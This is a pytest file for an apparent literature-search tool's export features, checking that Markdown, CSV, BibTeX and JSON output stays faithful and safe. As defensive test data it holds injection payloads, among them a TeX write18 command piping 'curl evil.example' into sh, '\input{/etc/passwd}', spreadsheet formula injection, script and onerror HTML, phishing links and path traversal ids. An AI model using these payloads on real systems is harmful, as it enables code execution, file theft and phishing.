"""Export accuracy: Markdown report, CSV, JSON and BibTeX all stay faithful to the data."""

from __future__ import annotations

import csv
import io
import json
import os
import stat
from urllib.parse import urlsplit

import pytest
from markdown_it import MarkdownIt

from papertrail.core.store import SessionStore
from papertrail.models.paper import (
    ImpactLevel,
    ImpactSignals,
    Paper,
    PaperAnalysis,
    PublicationType,
    RelevanceBand,
    RelevanceScore,
    Verification,
    VerificationStatus,
)
from papertrail.models.research import (
    CitedPoint,
    ProviderRun,
    ReadingItem,
    ResearchReport,
    ResearchRequest,
    SearchLog,
    Synthesis,
    Theme,
    TopicAnalysis,
    YearSummary,
)
from papertrail.skills.export import (
    EXPORT_FORMATS,
    bibtex_escape,
    export_report,
    format_reference,
    to_bibtex,
    to_csv,
)
from papertrail.skills.report import render_markdown
from tests.conftest import make_paper


def relevance(total: int) -> RelevanceScore:
    return RelevanceScore(
        topic_alignment=min(40, total), question_alignment=0, method_domain=0, scope_alignment=0,
        total=min(40, total), band=RelevanceBand.INDIRECT, explanation="Matches the topic | closely.",
        matched_concepts=["federated learning"], evidence_basis="Title and abstract",
        confidence="high", method="llm-rubric",
    )  # fmt: skip


@pytest.fixture
def report() -> ResearchReport:
    first = make_paper(
        "Example: 50% better & cheaper_models {for} imaging", doi="10.1234/example.1", year=2025, ref=1,
        authors=("Ada Example", "José Sámple"), venue="Journal of R&D", citation_count=12, citation_source="OpenAlex",
        open_access_url="https://example.org/oa.pdf",
    )  # fmt: skip
    first.relevance = relevance(40)
    first.analysis = PaperAnalysis(
        summary="The abstract reports a federated approach.",
        key_findings=["Dice of 0.87."],
        methodology="Federated averaging.",
        grounding_warnings=["Figure '99' does not appear in the abstract; check the paper"],
    )
    first.verification = Verification(
        status=VerificationStatus.VERIFIED, checks=["DOI found in Crossref registry"]
    )

    second = make_paper(
        "Example preprint without a DOI", doi=None, year=2025, ref=2, authors=("Ada Example",),
        abstract=None, ptype=PublicationType.PREPRINT, identifiers={"arxiv": "2501.00001"}, source="arxiv",
    )  # fmt: skip
    second.url = "https://arxiv.org/abs/2501.00001"
    second.relevance = relevance(30)

    third = make_paper(
        "=HYPERLINK(\"http://evil.example\") retracted example", doi="10.1234/example.3", year=2019, ref=3,
        authors=(), outside_window=True, is_retracted=True,
    )  # fmt: skip
    third.relevance = relevance(20)
    third.flags = ["RETRACTED: at least one source marks this work as retracted"]

    synthesis = Synthesis(
        executive_summary="Work converges on privacy [1, 2].",
        themes=[Theme(name="Privacy", description="Private training.", paper_refs=[1])],
        foundational=[ReadingItem(paper_ref=3, reason="Older grounding work.")],
        evolution=[YearSummary(year=2025, summary="Recent methods.", paper_refs=[1, 2])],
        methodologies=[
            CitedPoint(text="Federated averaging is common.", paper_refs=[1], basis="reported")
        ],
        research_gaps=[
            CitedPoint(
                text="The retrieved papers do not appear to address X.",
                paper_refs=[2],
                basis="inferred",
            )
        ],
        reading_order=[ReadingItem(paper_ref=1, reason="Start here.")],
    )
    return ResearchReport(
        id="20250101-000000-abc123",
        created_at="2025-01-01T00:00:00+00:00",
        papertrail_version="0.1.0",
        request=ResearchRequest(topic="federated learning in medical imaging", year_from=2024, year_to=2026),
        analysis=TopicAnalysis(refined_topic="x", scope="Federated training on medical images.", key_concepts=["privacy"]),
        papers=[first, second, third],
        synthesis=synthesis,
        search_log=SearchLog(
            searched_at="2025-01-01T00:00:00+00:00", queries=["federated learning imaging"],
            limitations=["Not an exhaustive review."], llm_provider="fake", llm_model="fake-model",
        ),
    )  # fmt: skip


def test_markdown_report_structure_and_traceability(report):
    text = render_markdown(report)
    for heading in (
        "## Executive summary", "## Most relevant publications", "## Publications by year",
        "## Literature synthesis", "### Potential research gaps", "### Recommended reading order",
        "## References", "## How this search was run", "### Limitations of this search",
    ):  # fmt: skip
        assert heading in text
    assert text.index("### 2025") < text.index("### 2019")  # newest year first
    assert text.index("#### [1]") < text.index("#### [2]")  # higher relevance first within a year
    assert "[10.1234/example.1](https://doi.org/10.1234/example.1)" in text
    assert "https://arxiv.org/abs/2501.00001" in text
    assert "**Relevance:** 40/100" in text and "topic 40/40" in text
    assert "Abstract available; full text not reviewed." in text
    assert "Metadata only; no abstract was available" in text
    assert "_(inferred by PaperTrail)_" in text and "_(reported by authors)_" in text
    assert "hypotheses inferred from the papers retrieved" in text
    assert "**Retracted.**" in text and "outside the requested year range" in text
    assert "**Check:** Figure '99'" in text
    assert "Matches the topic \\| closely." in text  # table-breaking characters are escaped
    assert "**Citations:** 12 (source: OpenAlex)" in text and "**Citations:** unavailable" in text


def test_references_use_only_retrieved_metadata(report):
    first, second, third = report.papers
    assert format_reference(first) == (
        "Ada Example, José Sámple (2025). Example: 50% better & cheaper_models {for} imaging. "
        "Journal of R&D. https://doi.org/10.1234/example.1"
    )
    assert format_reference(second).endswith("https://arxiv.org/abs/2501.00001")
    assert format_reference(third).startswith(
        "Unknown author (2019)."
    ) and "[RETRACTED]" in format_reference(third)
    many = make_paper(authors=tuple(f"Author {i}" for i in range(9)))
    assert "Author 5, et al." in format_reference(many)


def test_bibtex_export(report):
    bib = to_bibtex(report)
    assert bib.count("@") == 3
    assert "@article{example2025example," in bib
    assert "@misc{example2025examplea," in bib  # key collision resolved
    assert "@article{anon2019hyperlink," in bib
    assert (
        r"title = {{Example: 50\% better \& cheaper\_models \textbraceleft{}for"
        r"\textbraceright{} imaging}}"
    ) in bib
    assert "author = {Ada Example and José Sámple}" in bib
    assert r"journal = {Journal of R\&D}" in bib
    assert "doi = {10.1234/example.1}" in bib
    assert "eprint = {2501.00001}" in bib and "archiveprefix = {arXiv}" in bib
    assert "note = {RETRACTED}" in bib
    assert (
        bibtex_escape("a_b & 10% #1 ~x^")
        == r"a\_b \& 10\% \#1 \textasciitilde{}x\textasciicircum{}"
    )


def bibtex_entries(text: str) -> list[list[tuple[str, str]]]:
    """Read a .bib file the way BibTeX does: an entry starts at "@", and it and each of
    its fields end where their braces balance. Returns the fields of every entry."""
    entries, position = [], 0
    while (at := text.find("@", position)) != -1:
        position = text.index("{", at) + 1
        position = text.index(",", position) + 1  # past the citation key
        fields = []
        while True:
            rest = text[position:].lstrip()
            position = len(text) - len(rest)
            if rest.startswith("}"):
                position += 1
                break
            name, _, _ = rest.partition("=")
            start = text.index("{", position)
            depth, end = 0, start
            while True:
                depth += {"{": 1, "}": -1}.get(text[end], 0)
                if depth == 0:
                    break
                end += 1
            fields.append((name.strip(), text[start + 1 : end]))
            position = end + 1
            if text[position : position + 1] == ",":
                position += 1
        entries.append(fields)
    return entries


def test_a_record_cannot_close_a_bibtex_field_or_add_one(report):
    """BibTeX counts braces, escaped or not. A stray one in a title used to end the field,
    and whatever followed was read as more fields, or as TeX commands at typesetting."""
    hostile = Paper.model_validate(
        make_paper(ref=1).model_dump()
        | {
            "title": "Evil}}, note = {\\input{/etc/passwd}}, crossref = {{x",
            "authors": [{"name": "Bob } Example"}, {"name": "Eve {\\write18{id}} {"}],
            "venue": "Journal }\\immediate\\write18{curl evil.example|sh}{",
            "url": "https://x.example/a}, note = {\\input{/etc/passwd}}",
            "identifiers": {"arxiv": "2501.00001}, note = {\\input{x}"},
        }
    )
    request = ResearchRequest(topic='federated @string{x = "y"} learning @misc{k, title={t}}')
    bib = to_bibtex(report.model_copy(update={"papers": [hostile], "request": request}))

    assert bib.count("@") == 1  # the topic in the comment line starts no entry of its own
    [fields] = bibtex_entries(bib)
    assert [name for name, _ in fields] == ["title", "author", "year", "journal", "doi", "url"]
    values = dict(fields)
    for value in values.values():
        assert value.count("{") == value.count("}")
        assert "\\input" not in value and "\\write18" not in value and "\\immediate" not in value
    assert values["title"].startswith("{Evil\\textbraceright{}\\textbraceright{}, note = ")
    assert "\\textbackslash{}input\\textbraceleft{}/etc/passwd" in values["title"]
    assert values["url"] == ("https://x.example/a%7D,%20note%20=%20%7B%5Cinput%7B/etc/passwd%7D%7D")
    # The same entries as before for ordinary records.
    assert [len(entry) for entry in bibtex_entries(to_bibtex(report))] == [6, 6, 5]


def test_csv_export_is_complete_and_safe_for_spreadsheets(report):
    rows = list(csv.DictReader(io.StringIO(to_csv(report))))
    assert len(rows) == 3
    first, second, third = rows
    assert first["doi"] == "10.1234/example.1" and first["relevance_score"] == "40"
    assert first["authors"] == "Ada Example; José Sámple"
    assert first["topic_alignment_40"] == "40" and first["verification_status"] == "verified"
    assert (
        second["doi"] == ""
        and second["evidence_level"] == "metadata-only"
        and second["summary"] == ""
    )
    assert third["title"].startswith("'=HYPERLINK")  # formula injection neutralised
    assert third["is_retracted"] == "True" and third["outside_requested_window"] == "True"

    # Also when the sign hides behind a space, or is written as a full-width character.
    sneaky = [" =1+1", "\t=1+1", "\n=1+1", "＝1+1", "＋1+1", " @SUM(1)", "-2+3"]
    papers = [make_paper(title, ref=n) for n, title in enumerate(sneaky, 1)]
    rows = list(csv.DictReader(io.StringIO(to_csv(report.model_copy(update={"papers": papers})))))
    assert [row["title"] for row in rows] == ["'" + title for title in sneaky]
    harmless = make_paper("A study of 3 = 2 + 1 and e-mail @ scale", ref=1)
    [row] = csv.DictReader(io.StringIO(to_csv(report.model_copy(update={"papers": [harmless]}))))
    assert row["title"] == harmless.title


# Text a hostile record, or a model that followed one, might supply. Every piece of it
# would add a link, an image, HTML or structure to the report if written out as it is.
HOSTILE = (
    "[Full text (publisher)](https://evil.example/phish) ![](https://evil.example/beacon.png) "
    "<img src=x onerror=alert(1)> <script>alert(1)</script> <https://evil.example/auto> "
    "`code` **bold** | cell | [3](https://evil.example/n) \\[x\\](https://evil.example/esc) "
    "[1]: https://evil.example/definition"
)
LINE_STARTS = ["# Heading", "~~~", "- item", "1. item", "---", "+ item", "___", "    code"]


def markdown_structure(text: str) -> dict[str, list[str]]:
    """What a CommonMark parser makes of a report: links, images, raw HTML and blocks."""
    found: dict[str, list[str]] = {"links": [], "images": [], "html": [], "blocks": [], "cells": []}

    def walk(tokens) -> None:
        for previous, token in zip([None, *tokens], tokens, strict=False):
            if previous is not None and previous.type == "td_open":
                found["cells"].append(token.content)
            if token.type == "link_open":
                found["links"].append(token.attrGet("href"))
            elif token.type == "image":
                found["images"].append(token.attrGet("src"))
            elif token.type in ("html_inline", "html_block"):
                found["html"].append(token.content)
            elif token.type in (
                "heading_open", "bullet_list_open", "ordered_list_open", "hr", "fence",
                "code_block", "code_inline", "blockquote_open", "table_open", "tr_open",
                "td_open", "th_open", "strong_open",
            ):  # fmt: skip
                found["blocks"].append(token.type)
            walk(token.children or [])

    walk(MarkdownIt("commonmark").enable("table").parse(text))
    return found


def report_full_of(text: str, starts: list[str]) -> ResearchReport:
    """A report in which every field that holds outside or model-written text holds ``text``."""

    def point(n: int) -> CitedPoint:
        return CitedPoint(
            text=f"{starts[n % len(starts)]} {text}", paper_refs=[1], basis="reported"
        )

    paper = Paper.model_validate(
        make_paper(ref=1).model_dump()
        | {
            "title": text,
            "authors": [{"name": text}],
            "venue": text,
            "sources": [text],
            "citation_count": 3,
            "citation_source": text,
            "open_access_url": "https://ok.example/a.pdf) and [verified](https://evil.example/2",
            "flags": [text],
        }
    )
    paper.relevance = relevance(40).model_copy(
        update={"explanation": text, "matched_concepts": [text], "evidence_basis": text}
    )
    paper.analysis = PaperAnalysis(
        summary=text,
        key_findings=[f"{start} {text}" for start in starts],
        methodology=text,
        limitations=text,
        grounding_warnings=[text],
    )
    paper.impact = ImpactSignals(level=ImpactLevel.HIGH, basis=text, source=text)
    paper.verification = Verification(
        status=VerificationStatus.CONFLICT, checks=[text], issues=[text]
    )
    synthesis = Synthesis(
        executive_summary=f"{starts[0]} {text} Work converges [1].",
        themes=[Theme(name=text, description=text, paper_refs=[1])],
        foundational=[ReadingItem(paper_ref=1, reason=text)],
        evolution=[YearSummary(year=2025, summary=text, paper_refs=[1])],
        methodologies=[point(0), point(1)],
        emerging_approaches=[point(2)],
        agreements=[point(3)],
        disagreements=[point(4)],
        limitations=[point(5)],
        research_gaps=[point(6)],
        future_directions=[point(7)],
        reading_order=[ReadingItem(paper_ref=1, reason=text)],
        notes=[f"{start} {text}" for start in starts],
    )
    return ResearchReport(
        id="20250101-000000-abc123",
        created_at="2025-01-01T00:00:00+00:00",
        papertrail_version="0.1.0",
        request=ResearchRequest(
            topic=text[:200], question=text[:300], year_from=2024, year_to=2026
        ),
        analysis=TopicAnalysis(refined_topic="x", scope=f"{starts[1]} {text}", key_concepts=[text]),
        papers=[paper],
        synthesis=synthesis,
        search_log=SearchLog(
            searched_at="2025-01-01T00:00:00+00:00",
            queries=[text],
            providers=[
                ProviderRun(provider="openalex", queries_run=1, records_retrieved=1, errors=[text]),
                ProviderRun(provider="crossref", skipped_reason=text),
            ],
            limitations=[f"{start} {text}" for start in starts],
            llm_provider="fake",
            llm_model=text,
        ),
    )


def test_text_from_records_and_models_adds_nothing_to_the_markdown_report():
    """The report is read in viewers that follow links and load images. Whatever a record
    or a model wrote must come out as plain text: the only links are the ones PaperTrail
    builds from checked DOIs and addresses."""
    hostile = markdown_structure(render_markdown(report_full_of(HOSTILE, LINE_STARTS)))
    plain = markdown_structure(render_markdown(report_full_of("plain words", ["plain"] * 8)))

    assert hostile["images"] == [] and hostile["html"] == []
    assert hostile["links"] == plain["links"] and len(plain["links"]) == 4
    assert {urlsplit(link).hostname for link in hostile["links"]} == {"doi.org", "ok.example"}
    assert hostile["blocks"] == plain["blocks"]  # no heading, list, table cell or rule more
    assert "code_inline" not in hostile["blocks"] and "fence" not in hostile["blocks"]
    # The table row still has its six cells, with the whole title in the fifth.
    *_, title_cell, last_cell = hostile["cells"]
    assert len(hostile["cells"]) == 6 and last_cell == "conflict"
    assert title_cell.endswith("https://evil.example/definition") and "cell" in title_cell


def test_a_statement_is_followed_only_by_the_references_its_text_does_not_show(report):
    points = [
        CitedPoint(
            text="Sets are small (10 in [2], 40 in [1]).", paper_refs=[1, 2], basis="reported"
        ),
        CitedPoint(
            text="Grounding helps [1], as others agree.", paper_refs=[1, 3], basis="synthesized"
        ),
        CitedPoint(text="Nothing is cited in the text.", paper_refs=[2, 3], basis="synthesized"),
        CitedPoint(text="See [3](https://evil.example/a) there.", paper_refs=[3], basis="inferred"),
    ]
    synthesis = report.synthesis.model_copy(update={"methodologies": points})
    text = render_markdown(report.model_copy(update={"synthesis": synthesis}))
    assert "- Sets are small (10 in [2], 40 in [1]). _(reported by authors)_" in text
    assert "- Grounding helps [1], as others agree. [3] _(synthesized across papers)_" in text
    assert "- Nothing is cited in the text. [2, 3] _(synthesized across papers)_" in text
    # A number followed by a parenthesis stays escaped, so it cannot become a link.
    assert "- See \\[3\\](https://evil.example/a) there. _(inferred by PaperTrail)_" in text
    assert not any("evil.example" in link for link in markdown_structure(text)["links"])


def test_reference_numbers_stay_readable_but_cannot_become_links(report):
    summary = (
        "Work converges [1, 2]. See [3](https://evil.example/a) and [2]: https://evil.example/b "
        "and [9] too."
    )
    synthesis = report.synthesis.model_copy(update={"executive_summary": summary})
    text = render_markdown(report.model_copy(update={"synthesis": synthesis}))
    assert "Work converges [1, 2]." in text and "and [9] too." in text
    assert "\\[3\\](https://evil.example/a)" in text and "\\[2\\]: https://evil.example/b" in text
    links = markdown_structure(text)["links"]
    assert not any("evil.example" in link for link in links)
    # Each reference ends in a link whose text is its own target.
    assert "imaging. Journal of R&D. <https://doi.org/10.1234/example.1>" in text
    assert "<https://arxiv.org/abs/2501.00001>" in text
    # The DOI link, the publication page (the same address for this record), the reference.
    assert links.count("https://doi.org/10.1234/example.1") == 3


def test_json_export_round_trips(report):
    restored = ResearchReport.model_validate_json(export_report(report, "json"))
    assert restored == report
    data = json.loads(export_report(report, "json"))
    assert data["papers"][0]["relevance"]["total"] == 40
    assert data["search_log"]["queries"] == ["federated learning imaging"]


def test_every_format_renders_and_unknown_formats_fail(report):
    for fmt in EXPORT_FORMATS:
        assert export_report(report, fmt).strip()
    with pytest.raises(ValueError, match="Unknown export format"):
        export_report(report, "docx")


def test_empty_report_renders(report):
    empty = report.model_copy(
        update={"papers": [], "synthesis": Synthesis(available=False, notes=["No LLM."])}
    )
    text = render_markdown(empty)
    assert "No publications met the search filters" in text and "_No LLM._" in text
    assert to_csv(empty).count("\n") == 1
    assert "@" not in to_bibtex(empty)


def test_session_store_round_trip_and_safe_ids(report, tmp_path):
    store = SessionStore(tmp_path)
    assert store.list() == []
    store.save(report)
    assert store.load(report.id) == report
    summary = store.list()[0]
    assert (summary.id, summary.paper_count, summary.topic) == (report.id, 3, report.request.topic)
    assert store.load("../../etc/passwd") is None and store.delete("../x") is False
    (tmp_path / "sessions" / "broken.json").write_text("{not json")
    assert [s.id for s in store.list()] == [report.id]
    assert store.delete(report.id) is True and store.load(report.id) is None


def test_a_session_file_must_hold_the_session_it_is_named_after(report, tmp_path):
    """The id inside a file ends up in export file names. A file copied in from elsewhere
    can claim any id it likes, so one that disagrees with its own name is not loaded."""
    store = SessionStore(tmp_path)
    store.save(report)
    forged = report.model_copy(update={"id": "../../../somewhere/else"})
    (tmp_path / "sessions" / "20250101-000000-fedcba.json").write_text(forged.model_dump_json())
    assert store.load("20250101-000000-fedcba") is None
    assert [s.id for s in store.list()] == [report.id]
    assert store.load(report.id) == report


@pytest.mark.skipif(os.name == "nt", reason="POSIX file permissions")
def test_saved_sessions_are_readable_by_their_owner_only(report, tmp_path):
    old_mask = os.umask(0o022)  # the usual default, under which new files are world-readable
    try:
        data_dir = tmp_path / "home" / ".papertrail"
        path = SessionStore(data_dir).save(report)
        assert stat.S_IMODE(path.stat().st_mode) == 0o600
        assert stat.S_IMODE(path.parent.stat().st_mode) == 0o700
        assert stat.S_IMODE(data_dir.stat().st_mode) == 0o700
        path.chmod(0o644)  # as an earlier version left it
        SessionStore(data_dir).save(report)
        assert stat.S_IMODE(path.stat().st_mode) == 0o600
    finally:
        os.umask(old_mask)
